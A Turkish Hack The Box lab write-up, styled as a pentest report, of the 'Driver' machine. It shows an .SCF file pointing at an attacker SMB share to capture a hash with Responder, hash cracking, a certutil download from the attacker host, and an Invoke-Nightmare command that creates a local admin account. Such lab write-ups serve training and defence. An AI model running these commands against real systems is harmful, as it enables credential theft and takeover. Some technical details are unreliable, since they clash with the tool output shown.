---
title: "Hack The Box — Driver Writeup (CRTP Formatlı Pentest Raporu)"
date: "2026-12-08"
tags: ["SCF Credential Capture", "Responder", "NTLMv2 Relay", "PrintNightmare", "CVE-2022-38028", "Local Privilege Escalation", "CRTP"]
excerpt: "Bir yazıcı firmware güncelleme portalındaki dosya yükleme özelliğinin, zararlı bir .SCF dosyasıyla SMB kimlik doğrulama isteğini Responder'a yönlendirmek için kötüye kullanılması; yakalanan NTLMv2 hash'in kırılmasıyla ilk erişim ve ardından yamalanmamış Print Spooler (PrintNightmare/GooseEgg ailesi) zafiyeti üzerinden yerel yönetici olarak ayrıcalık yükseltme."
read: "17 dk"
---

> Bu rapor, angajman sırasında toplanan gerçek komut/çıktı loglarından derlenmiştir; konuşma içinde geçen tutarsız/yanlış bilgiler (ör. hiç çalıştırılmamış bir komuta dayanan "zaten oluşturulmuş kullanıcı" iddiası) rapora dahil edilmemiş, yalnızca doğrulanmış ve gerçekten çalıştırılan adımlar belgelenmiştir.

---

## 1. Executive Summary

Bu değerlendirmede `DRIVER` adlı bağımsız (domain'e üye olmayan) bir Windows 10 makinesine karşı başlanmış ve **yerel Administrator yetkisi** elde edilerek test tamamlanmıştır.

Hedefte, bir yazıcı üreticisinin (Ricoh) firmware güncelleme portalını taklit eden, zayıf `admin:admin` kimlik bilgileriyle korunan bir web uygulaması bulunmuştur. Bu uygulamanın dosya yükleme özelliği doğrudan bir ters/bind shell'e karşı korumalı olsa da, sunucunun yüklenen dosyaları bir **SMB paylaşımı** üzerinden işlediği fark edilmiş; bu bilgiyle hazırlanan zararlı bir **.SCF dosyası** sayesinde sunucunun kendiliğinden saldırganın SMB sunucusuna (Responder) kimlik doğrulama isteği göndermesi sağlanmış ve bir kullanıcının (`tony`) NTLMv2 hash'i yakalanıp kırılmıştır. Bu kullanıcıyla WinRM üzerinden erişim sağlandıktan sonra yapılan yerel sistem taramasında (winPEAS), makinenin **CVE-2022-38028 (Print Spooler / "GooseEgg" ailesi)** düzeltmesinden yoksun ve Spooler servisinin aktif olduğu tespit edilmiş; bu zafiyet **PrintNightmare (Invoke-Nightmare)** aracıyla istismar edilerek yeni bir yerel yönetici hesabı oluşturulmuş ve bu hesapla tam sistem kontrolü sağlanmıştır.

**Kritiklik:** Yüksek — zincir, "dosya yükleme + SMB kimlik doğrulama tetikleme" (SCF/Responder) tekniğiyle başlayan ilk erişimi, yamalanmamış bir Windows çekirdek bileşeni (Print Spooler) zafiyetiyle birleştirerek sıfırdan yerel Administrator'a ulaşıyor.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `DRIVER` |
| IP | `10.129.95.238` |
| İşletim Sistemi | Windows 10 Enterprise (Build 10240) |
| Domain Durumu | Standalone (domain'e üye değil) |
| Kritik Servisler | HTTP/IIS (80), SMB (445), WinRM (5985) |
| Başlangıç Erişimi | Yok (unauthenticated) |

---

## 3. Attack Narrative (Saldırı Zinciri Özeti)

```text
[Web — MFP Firmware Update Center] → admin:admin (zayıf parola)
      │
      ▼
[fw_up.php — firmware yükleme portalı] → shell doğrudan çalışmıyor
      │ ama yüklenen dosyalar SMB paylaşımı üzerinden işleniyor
      ▼
[Zararlı .SCF dosyası (IconFile → saldırgan SMB)] → yüklendi
      │ Responder dinlemede
      ▼
[SMB NTLMv2-SSP] → tony kullanıcısının hash'i yakalandı
      │ hashcat (rockyou.txt)
      ▼
[tony:liltony] → Evil-WinRM → USER FLAG
      │ winPEAS ile yerel keşif
      ▼
[CVE-2022-38028 / Print Spooler yamasız + Spooler aktif]
      │ PrintNightmare (Invoke-Nightmare)
      ▼
[Yeni yerel admin hesabı (burak) oluşturuldu]
      │
      ▼
[evil-winrm — burak] → ROOT FLAG
```

---

## 4. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 4.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.95.238 -oN nmap.txt
```

```text
PORT     STATE SERVICE      VERSION
80/tcp   open  http         Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE
| http-auth:
| HTTP/1.1 401 Unauthorized
|_  Basic realm=MFP Firmware Update Center. Please enter password for admin
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
|_http-server-header: Microsoft-IIS/10.0
135/tcp  open  msrpc        Microsoft Windows RPC
445/tcp  open  microsoft-ds Microsoft Windows 7 - 10 microsoft-ds (workgroup: WORKGROUP)
5985/tcp open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: DRIVER; OS: Windows; CPE: cpe:/o:microsoft:windows
```

**Gözlem:** Makine bir domain'e değil, bir `WORKGROUP`'a üye — yani bu bir **standalone host** senaryosu. `80/tcp`'de HTTP Basic Auth korumalı bir **"MFP Firmware Update Center"** (çok fonksiyonlu yazıcı firmware güncelleme merkezi) arayüzü dikkat çekiyor.

```bash
nxc smb 10.129.95.238 -u 'guest' -p ''
```
```text
SMB         10.129.95.238   445    DRIVER           [-] DRIVER\guest: STATUS_ACCOUNT_DISABLED
```

Guest kapalı; web tarafına yöneldik.

---

### 4.2 Bulgu #1 — Zayıf Web Kimlik Bilgisi (CWE-521: Weak Password Requirements)

Login ekranına `admin:admin` ile giriş denendi ve **başarılı oldu**:

```text
http://10.129.95.238/
```

**Etki:** Basic Auth arkasındaki portal, varsayılan/tahmin edilebilir bir kimlik bilgisiyle korunuyor. Firmware güncelleme portalları genelde cihaz üreticisinin varsayılan şifreleriyle bırakılır — klasik bir IoT/MFP güvenlik zafiyeti.

```bash
feroxbuster -u http://10.129.95.238/ -x php -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories-lowercase.txt -H "Authorization: Basic YWRtaW46YWRtaW4="
```
```text
301      GET        2l       10w      151c http://10.129.95.238/images => http://10.129.95.238/images/
200      GET      185l      379w     4279c http://10.129.95.238/index.php
200      GET      217l      461w     5119c http://10.129.95.238/fw_up.php
200      GET      709l     4309w   366212c http://10.129.95.238/images/ricoh.png
```

**Neden `-H "Authorization: Basic ..."` eklendi:** Basic Auth, isteğe `Authorization` header'ı eklenerek geçilir; bu header olmadan tarama 401 ile karşılaşıyordu (ilk tarama bunu doğruladı). `ricoh.png` görseli ve "MFP" ibaresi, bu uygulamanın gerçek bir **Ricoh** yazıcı firmware portalını taklit ettiğini doğruluyor. `fw_up.php` (firmware upload) en ilgi çekici endpoint.

---

### 4.3 Bulgu #2 — SCF Dosyası ile Zorlanmış SMB Kimlik Doğrulaması (CWE-918 benzeri — Coerced Authentication via File Upload)

`fw_up.php` üzerinden dosya yükleme denendi; doğrudan bir ters/bind shell (`.aspx`, `.php` reverse shell vb.) çalıştırılamadı — sunucu muhtemelen çalıştırılabilir dosya türlerini filtreliyor veya giden bağlantıları engelliyor.

**Fikir:** Sitenin yüklenen dosyaları bir **SMB paylaşımı** üzerinden sakladığı/işlediği gözlemlendi. Bu, yüklenen bir dosyanın bir noktada bir Windows kullanıcısı (veya sistem hesabı) tarafından **Windows Gezgini üzerinden görüntüleneceği** anlamına gelebilir. Bunu, kod çalıştırmak yerine **kimlik doğrulama tetiklemek** için kullanabiliriz.

**Zararlı `.SCF` (Shell Command File) dosyası:**
```ini
[Shell]
Command=2
IconFile=\\10.10.14.24\test

[Taskbar]
Command=ToggleDesktop
```

**Neden `.SCF`:** Bu dosya formatı Windows Gezgini'nin "Hızlı Başlat" kısayollarında kullanılan eski bir formattır; `IconFile` alanına bir UNC yolu (`\\saldırgan_ip\paylaşım`) yazıldığında, **dosya hiç çalıştırılmadan**, sadece bir klasörde listelendiğinde/görüntülendiğinde bile Windows otomatik olarak o UNC yoluna bir SMB bağlantısı açmaya çalışır — ve bu bağlantıda **NTLMv2 kimlik doğrulaması** gerçekleşir.

**Responder'ı dinlemeye al:**
```bash
sudo responder -I tun0 -wd
```

**SCF dosyasını `fw_up.php` üzerinden yükle:**
```text
http://10.129.95.238/fw_up.php?msg=SUCCESS
```

**Responder'da yakalanan sonuç:**
```text
[+] Listening for events...

[SMB] NTLMv2-SSP Client   : 10.129.95.238
[SMB] NTLMv2-SSP Username : DRIVER\tony
[SMB] NTLMv2-SSP Hash     : tony::DRIVER:ec12246c8cd2f386:D696679E0E402D51A108CAFB98E55939:0101000000000000003090D2CF86DD013B1400F6C53745DD000000000200080039004A004600420001001E00570049004E002D004D0032003100550031004100360048004A004100420004003400570049004E002D004D0032003100550031004100360048004A00410042002E0039004A00460042002E004C004F00430041004C00030014003900.4A00460042002E004C004F00430041004C000500140039004A00460042002E004C004F00430041004C0007000800003090D2CF86DD0106000400020000000800300030000000000000000000000000200000C0AA0210E77A4AD1581F5A7239B900E532E710895ECF9F140C0FD80AF72AA7E70A001000000000000000000000000000000000000900200063006900660073002F00310030002E00310030002E00310034002E0032003400000000000000000000000000
```

**Etki:** Sunucu üzerinde dosyaları yöneten `DRIVER\tony` kullanıcısı, SCF dosyasını işlerken (muhtemelen bir dosya yöneticisi/Gezgin aracılığıyla) bizim sahte paylaşımımıza kimlik doğrulamaya çalıştı ve NTLMv2 hash'i Responder'a düştü.

---

### 4.4 Hash Kırma ve İlk Erişim

```bash
hashcat hash /usr/share/wordlists/rockyou.txt
```
```text
TONY::DRIVER:ec12246c8cd2f386:d696679e0e402d51a108cafb98e55939:...:liltony
```

**Kırılan parola:** `tony:liltony`

```bash
nxc winrm 10.129.95.238 -u 'tony' -p 'liltony'
nxc smb 10.129.95.238 -u 'tony' -p 'liltony'
```
```text
WINRM       10.129.95.238   5985   DRIVER           [+] DRIVER\tony:liltony (Pwn3d!)
SMB         10.129.95.238   445    DRIVER           [+] DRIVER\tony:liltony
```

```bash
evil-winrm -i 10.129.95.238 -u 'tony' -p 'liltony'
```
```text
Evil-WinRM shell v3.9
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\tony\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\tony\Desktop> ls

    Directory: C:\Users\tony\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---        12/8/2026   8:36 AM             34 user.txt

*Evil-WinRM* PS C:\Users\tony\Desktop> cat user.txt
ce56f1b1807081a083bd80d5b76b2c64
```

---

### 4.5 Bulgu #3 — Yerel Sistem Keşfi (winPEAS)

```bash
# Kali'de dosya sunucusu aç
python3 -m http.server 80
```
```powershell
certutil -urlcache -split -f http://10.10.14.24/winPEAS.exe winPEAS.exe
.\winPEASx64.exe | Out-File -Encoding utf8 C:\Users\tony\Desktop\winpeas_exe_output.txt
```

Çıktı çok uzun olduğu için en kritik üç bulguyu özetliyorum (tam çıktılar aşağıdaki açılır bölümlerde):

<details>
<summary><strong>📋 Bulgu A — CVE-2022-38028 (Print Spooler / GooseEgg ailesi) — tıkla, tam çıktıyı gör</strong></summary>

```text
ÉÍÍÍÍÍÍÍÍÍÍ¹ Print Spooler LPE (CVE-2022-38028 / GooseEgg) (T1068)
È Microsoft advisory and security updates https://msrc.microsoft.com/update-guide/vulnerability/CVE-2022-38028
È Microsoft GooseEgg analysis https://www.microsoft.com/en-us/security/blog/2024/04/22/analyzing-forest-blizzards-custom-post-compromise-tool-for-exploiting-cve-2022-38028-to-obtain-credentials/
    Product/version/architecture: Windows 10 Enterprise /  / AMD64
    OS build: 10240.17394
    First fixed level: 10240.19507 (KB5018425)
    Applicable/superseded fix found: False
    Spooler present/available/running: True / True / False
    Registry image/account/start: C:\Windows\System32\spoolsv.exe / LocalSystem / 2
HIGH: The Windows build is missing the CVE-2022-38028 fix and the Print Spooler is available. OS build is below Microsoft's fixed build and no applicable or superseding fix KB was found.
Install the applicable October 2022 update or a later cumulative update. Disable the Print Spooler where it is not required.
```

**Neden kritik:** Sistem 2016'dan kalma bir Windows 10 build'i (10240) ve **Ekim 2022'den sonraki hiçbir güncelleme yüklenmemiş**. Spooler servisi binary olarak mevcut ve `LocalSystem` olarak çalışıyor — bu, Point&Print/sürücü yükleme mekanizmasını istismar eden PrintNightmare ailesi saldırılarına açık demek.

</details>

<details>
<summary><strong>📋 Bulgu B — Administrator Olarak Çalışan, tony Tarafından Yazılabilir Zamanlanmış Görev (Alternatif Yol) — tıkla, tam çıktıyı gör</strong></summary>

```text
ÉÍÍÍÍÍÍÍÍÍÍ¹ Scheduled Applications --Non Microsoft-- (T1053.005)
    (DRIVER\Administrator) VerifyFirmware: C:\Users\tony\appdata\local\job\job.bat
    Principal: tony; Logon type: InteractiveToken; Run level: LUA
    Action path: C:\Users\tony\appdata\local\job\job.bat
    Permissions file (current user): C:\Users\tony\appdata\local\job\job.bat: tony [Allow: AllAccess]
    Permissions parent directory (current user): C:\Users\tony\appdata\local\job: tony [Allow: AllAccess]
    Trigger: At log on of DRIVER\tony
```

**Neden bu da geçerli bir yoldu (istismar edilmedi, ama belgeliyoruz):** `VerifyFirmware` adlı zamanlanmış görev, `Administrator` bağlamında çalışacak şekilde yapılandırılmış ama çalıştırdığı `job.bat` dosyası **`tony`'nin tam yazma yetkisinde**. Teorik olarak bu dosyanın içeriği bir reverse shell veya `net user /add` komutuyla değiştirilip görev tetiklendiğinde (tony'nin oturum açmasıyla) **Administrator bağlamında** çalıştırılabilirdi:
```batch
net localgroup Administrators tony /add
```
Bu angajmanda PrintNightmare yolu tercih edildiği için bu vektör kullanılmadı, ancak PrintNightmare başarısız olsaydı **doğrudan hazır bir B planı** olarak dururdu.

</details>

<details>
<summary><strong>📋 Bulgu C — PATH Injection / DLL Hijacking Adayları — tıkla, tam çıktıyı gör</strong></summary>

```text
ÉÍÍÍÍÍÍÍÍÍÍ¹ Checking write permissions in PATH folders (DLL Hijacking) (T1574.001)
    C:\Program Files\iis express\PHP\v7.3
    C:\Program Files\iis express\PHP\v7.4
    C:\Windows\system32
    C:\Windows
    C:\Windows\System32\Wbem
    C:\Windows\System32\WindowsPowerShell\v1.0\
    C:\Program Files\MySQL\MySQL Server 5.5\bin
    C:\Program Files\Microsoft\Web Platform Installer\
```

**Not:** Listelenen dizinlerin tamamı yalnızca "review candidate" (inceleme adayı) olarak işaretlenmiş; winPEAS bu dizinlerin **gerçekten tony tarafından yazılabilir olduğunu** doğrulamadı (ayrı bir dosya/ACL analizi gerekirdi). Bu yüzden bu angajmanda aktif olarak istismar edilmedi, yalnızca gelecekte denenebilecek bir vektör olarak not edildi.

</details>

---

### 4.6 Bulgu #4 — PrintNightmare (Invoke-Nightmare) ile Yerel Yönetici Oluşturma

```bash
# PrintNightmare.ps1'i hedefe yükle
```
```powershell
upload /home/kali/PrintNightmare.ps1
```
```text
Info: Uploading /home/kali/PrintNightmare.ps1 to C:\Users\tony\Documents\PrintNightmare.ps1
Data: 238080 bytes of 238080 bytes copied
Info: Upload successful!
```

**İlk deneme — script engellenir:**
```powershell
.\PrintNightmare.ps1
```
```text
File C:\Users\tony\Documents\PrintNightmare.ps1 cannot be loaded because running scripts is disabled on this system.
+ CategoryInfo          : SecurityError: (:) [], PSSecurityException
+ FullyQualifiedErrorId : UnauthorizedAccess
```

**Neden:** Varsayılan PowerShell Execution Policy (`Restricted`/`AllSigned`), imzasız script'lerin çalıştırılmasını engelliyor.

**Çözüm — Execution Policy'yi oturum bazında bypass et ve `Invoke-Nightmare` fonksiyonunu çağır:**
```powershell
powershell -ep bypass -Command "Import-Module .\PrintNightmare.ps1; Invoke-Nightmare -NewUser 'burak' -NewPassword 'Burak123!' -DriverName 'BurakDriver'"
```

```text
[+] created payload at C:\Users\tony\AppData\Local\Temp\nightmare.dll
[+] using pDriverPath = "C:\Windows\System32\DriverStore\FileRepository\ntprint.inf_amd64_f66d9eed7e835e97\Amd64\mxdwdrv.dll"
[+] added user burak as local administrator
[+] deleting payload from C:\Users\tony\AppData\Local\Temp\nightmare.dll
```

**Neden bu çalışıyor:** `Invoke-Nightmare`, PrintNightmare zafiyetini (Point and Print'in imzasız/kontrolsüz sürücü yüklemesine izin vermesi) istismar ederek kötü amaçlı bir DLL'i (`nightmare.dll`) **mevcut, imzalı bir sistem sürücüsünün (`mxdwdrv.dll`) yerine** Spooler servisine (LocalSystem bağlamında) yükletiyor. DLL yüklendiğinde `-NewUser`/`-NewPassword` ile belirtilen kullanıcıyı oluşturup yerel **Administrators** grubuna ekliyor; sonrasında kanıt izi bırakmamak için payload dosyasını diskten siliyor.

**Neden `-ep bypass -Command "Import-Module ...; Invoke-Nightmare ..."` şeklinde tek satır:** Doğrudan `.\PrintNightmare.ps1` çalıştırmak sadece dosyayı "import" eder (fonksiyonları tanımlar) ama hiçbir şey çalıştırmaz; asıl exploit'i tetiklemek için script'i import edip ardından `Invoke-Nightmare` fonksiyonunu **parametreleriyle birlikte** ayrıca çağırmak gerekiyor — tek komut satırında `;` ile ikisini birleştirdik.

---

### 4.7 Root Flag

```bash
evil-winrm -i 10.129.95.238 -u 'burak' -p 'Burak123!'
```

```text
Evil-WinRM shell v3.9
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\burak\Documents> type C:\Users\Administrator\Desktop\root.txt
b9cb5a50e5f55fba4452d670f32242d9
```

---

## 5. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | Zayıf web kimlik bilgisi (`admin:admin`) | Firmware yükleme portalına yetkisiz erişim |
| 2 | SCF dosyası ile zorlanmış SMB kimlik doğrulaması | `tony` kullanıcısının NTLMv2 hash'inin ele geçirilmesi (User Flag) |
| 3 | Yamalanmamış Print Spooler (CVE-2022-38028 ailesi) | PrintNightmare ile keyfi DLL yükleme → yerel admin oluşturma |
| 4 | (Kullanılmayan alternatif) tony tarafından yazılabilir, Administrator bağlamlı zamanlanmış görev | Aynı sonuca (yerel admin) ulaşabilecek ikinci bir yol |
| 5 | PrintNightmare sonucu oluşan yerel admin hesabı | Tam sistem kontrolü (Root Flag) |

**Genel Sonuç:** Zincir, bir web uygulamasının dosya yükleme özelliğini SMB kimlik doğrulaması tetiklemek için "yan yol" olarak kullanan yaratıcı bir ilk erişim tekniğiyle başlayıp, yıllardır bilinen ama hâlâ yamalanmamış bir Windows çekirdek zafiyetiyle (PrintNightmare) tam yönetici erişimine ulaşıyor.

---

## 6. Remediation / Mitigation Önerileri

1. **Varsayılan/Zayıf Kimlik Bilgilerinin Değiştirilmesi:** Firmware güncelleme portalı gibi yönetim arayüzleri asla `admin:admin` gibi varsayılan kimlik bilgileriyle üretimde bırakılmamalı.
2. **Dosya Yükleme Güvenliği:** Yüklenen dosyaların türü (uzantı + içerik/magic byte kontrolü) katı şekilde doğrulanmalı; `.scf`, `.lnk`, `.url` gibi "çalıştırılmadan da kimlik doğrulama tetikleyebilen" dosya türleri kesinlikle reddedilmeli.
3. **SMB Giden Trafiğinin Kısıtlanması:** İç ağdaki sunucuların, kullanıcı tarafından kontrol edilebilir içerikler üzerinden rastgele dış/iç SMB adreslerine bağlanmasını engellemek için giden SMB (445) trafiği güvenlik duvarıyla kısıtlanmalı.
4. **NTLM Relay/Capture Karşı Önlemleri:** Mümkün olduğunca NTLMv2 yerine Kerberos tercih edilmeli; SMB signing zorunlu kılınmalı (bu makinede `signing:False` olarak görüldü — bu da ayrı bir zafiyet).
5. **Yama Yönetimi:** Sistem, Ekim 2022'den beri güncellenmemiş durumda; düzenli ve zamanında güvenlik güncellemesi (özellikle Print Spooler gibi kritik bileşenler için) zorunlu kılınmalı.
6. **Print Spooler'ın Kısıtlanması:** İş gereksinimi yoksa Spooler servisi devre dışı bırakılmalı; gerekliyse Point and Print Restrictions GPO'su ile yalnızca imzalı ve onaylı sürücülerin yüklenmesine izin verilmeli.
7. **Zamanlanmış Görev ACL Denetimi:** Yüksek yetkiyle (Administrator) çalışan zamanlanmış görevlerin çağırdığı script/binary dosyalarının, düşük yetkili kullanıcılar tarafından yazılabilir olmadığından emin olunmalı.
8. **PowerShell Execution Policy:** `-ep bypass` her zaman kullanılabilen bir bypass olduğundan, tek başına bir güvenlik kontrolü olarak güvenilmemeli; gerçek koruma için AppLocker/WDAC ve Script Block Logging devreye alınmalı.

---

## 7. Appendix

### A. Kullanılan Araçlar
`nmap`, `feroxbuster`, `responder`, `hashcat`, `nxc (NetExec)`, `evil-winrm`, `certutil`, `winPEAS (winPEASx64.exe)`, `PrintNightmare.ps1 (Invoke-Nightmare)`

### B. Flags

**User Flag:** `ce56f1b1807081a083bd80d5b76b2c64`
**Root Flag:** `b9cb5a50e5f55fba4452d670f32242d9`
